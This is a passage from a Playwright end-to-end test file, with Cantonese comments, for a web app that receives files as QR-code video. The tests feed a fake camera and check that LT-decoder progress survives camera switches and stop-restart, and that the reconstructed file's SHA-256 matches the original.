      videoPath = join(workDir, 'partial.y4m');
      await buildQrVideo(videoPath, randomBytes(60_000, 0x7331));
    }, 120_000);

    /** 由統計面板讀 LT 解碼器收到幾多個新包（唔係符號數：重複嘅包都會令符號數上升）。 */
    const newPackets = (page: Page) =>
      page.evaluate(() => {
        const cell = [...document.querySelectorAll('#recv-stats .stat')].find(
          (el) => el.querySelector('.stat-key')!.textContent === 'FRAMES NEW/DUP/RED',
        );
        return Number((cell?.querySelector('.stat-val')?.textContent ?? '').split('/')[0]) || 0;
      });

    async function startReceiving(browser: Browser): Promise<Guarded> {
      const g = await guarded(browser, { permissions: ['camera'], serviceWorkers: 'block' });
      await g.page.goto(`${base}#receive`, { waitUntil: 'networkidle' });
      await g.page.click('#recv-start');
      await g.page.waitForSelector('#recv-scanning:not([hidden])', { timeout: 20_000 });
      await g.page.waitForFunction(
        () => {
          const cell = [...document.querySelectorAll('#recv-stats .stat')].find(
            (el) => el.querySelector('.stat-key')!.textContent === 'FRAMES NEW/DUP/RED',
          );
          return (Number((cell?.querySelector('.stat-val')?.textContent ?? '').split('/')[0]) || 0) >= 15;
        },
        undefined,
        { timeout: 60_000 },
      );
      return g;
    }

    it('換鏡頭唔會丟失已收到嘅進度，而且換完之後繼續有新包', async () => {
      // LT 解碼器嘅狀態同用邊個鏡頭完全無關 —— 收到嘅 block 就係收到咗。
      // 所以掃到一半發現用緊超廣角，換過主鏡應該可以繼續，唔使由頭嚟過。
      const browser = await chromium.launch({ executablePath: chromiumPath, args: fakeCameraArgs(videoPath) });
      try {
        const g = await startReceiving(browser);
        const before = await newPackets(g.page);
        expect(before).toBeLessThan(80); // 仲有新包可以收，先睇得出之後有冇進度

        // 全程抽樣 NEW 數（LT 狀態，唔係符號數）：一旦有下跌就係進度俾人清咗
        await g.page.evaluate(() => {
          const w = window as unknown as { __samples: number[] };
          w.__samples = [];
          setInterval(() => {
            const cell = [...document.querySelectorAll('#recv-stats .stat')].find(
              (el) => el.querySelector('.stat-key')!.textContent === 'FRAMES NEW/DUP/RED',
            );
            w.__samples.push(Number((cell?.querySelector('.stat-val')?.textContent ?? '').split('/')[0]) || 0);
          }, 100);
        });

        // 假鏡頭得一個裝置，所以選擇器唔會顯示 —— 直接叫個切換路徑
        const deviceId = await g.page.evaluate(async () => {
          const devices = await navigator.mediaDevices.enumerateDevices();
          return devices.find((d) => d.kind === 'videoinput')?.deviceId ?? '';
        });
        expect(deviceId, '假鏡頭應該列得到').not.toBe('');
        await g.page.evaluate((id) => {
          const sel = document.querySelector<HTMLSelectElement>('#camera-select')!;
          const opt = document.createElement('option');
          opt.value = id;
          opt.textContent = 'fake';
          sel.replaceChildren(opt);
          sel.value = id;
          sel.dispatchEvent(new Event('change', { bubbles: true }));
        }, deviceId);

        // 假鏡頭換咗之後會由片頭再播，頭一段全部係收過嘅包，所以要等耐少少
        await g.page.waitForTimeout(4000);
        const samples = await g.page.evaluate(() => (window as unknown as { __samples: number[] }).__samples);
        const drop = samples.findIndex((v, i) => i > 0 && v < samples[i - 1]!);
        expect(drop, `第 ${drop} 個取樣由 ${samples[drop - 1]} 跌到 ${samples[drop]} —— 換鏡頭清走咗進度`).toBe(-1);
        expect(samples[0]!).toBeGreaterThanOrEqual(before);
        expect(samples.at(-1)!, '換鏡頭之後冇新包 —— 接收停咗').toBeGreaterThan(before);
        expect(await g.page.isVisible('#recv-scanning')).toBe(true);
        await expectNothingLeft(g);
      } finally {
        await browser.close();
      }
    }, 240_000);

    it('停咗再開鏡頭會接住之前嘅進度，唔使由頭嚟過', async () => {
      // 撳錯停止、或者轉咗去發送 tab 再返嚟：收咗一半嘅 block 唔應該冇晒
      const browser = await chromium.launch({ executablePath: chromiumPath, args: fakeCameraArgs(videoPath) });
      try {
        const g = await startReceiving(browser);
        await g.page.click('#recv-stop');
        await g.page.waitForSelector('#recv-setup:not([hidden])');
        const stopped = await newPackets(g.page);
        expect(stopped).toBeGreaterThanOrEqual(15);

        await g.page.click('#recv-start');
        await g.page.waitForSelector('#recv-scanning:not([hidden])', { timeout: 20_000 });
        // 一開返就係之前個數，唔係由 0 開始
        expect(await newPackets(g.page)).toBeGreaterThanOrEqual(stopped);
        await g.page.waitForFunction(
          (n) => {
            const cell = [...document.querySelectorAll('#recv-stats .stat')].find(
              (el) => el.querySelector('.stat-key')!.textContent === 'FRAMES NEW/DUP/RED',
            );
            return (Number((cell?.querySelector('.stat-val')?.textContent ?? '').split('/')[0]) || 0) > n;
          },
          stopped,
          { timeout: 30_000 },
        );
        await expectNothingLeft(g);
      } finally {
        await browser.close();
      }
    }, 240_000);
  });

  it('接收端：用假鏡頭餵一條 QR 影片，完整還原並驗到 SHA-256', async () => {
    const videoPath = join(workDir, 'qr.y4m');
    const { sha256: hash, fileName } = await buildQrVideo(videoPath, randomBytes(9_000, 0xcafe));

    const browser = await chromium.launch({ executablePath: chromiumPath, args: fakeCameraArgs(videoPath) });
    try {
      // 封鎖 SW：解碼 worker 行「blob: 啟動器」嗰條路
      const g = await guarded(browser, { permissions: ['camera'], serviceWorkers: 'block' });
      await g.page.goto(`${base}#receive`, { waitUntil: 'networkidle' });
      await g.page.click('#recv-start');
      await g.page.waitForSelector('#recv-scanning:not([hidden])', { timeout: 20_000 });
      // 影片係循環播嘅，所以收唔齊都會一路試落去
      await g.page.waitForSelector('#recv-done:not([hidden])', { timeout: 120_000 });

      const banner = (await g.page.textContent('#recv-banner'))!;
      const meta = (await g.page.textContent('#recv-meta'))!;
      const stats = await readStats(g.page, '#recv-stats');

      expect(banner).toContain('傳輸完成');
      expect(banner).not.toContain('對唔上');
      // 接收端顯示嘅 hash 要同我哋餵入去嘅原檔一模一樣
      expect(meta).toContain(hash);
      expect(meta).toContain(fileName);
      // ROI 鎖定應該喺過程中生效過
      expect(stats['LOCK']).toBe('鎖定');
      expect(Number(stats['DECODE FPS'])).toBeGreaterThan(0);
      await expectNothingLeft(g);
    } finally {
      await browser.close();
    }
  }, 240_000);
});
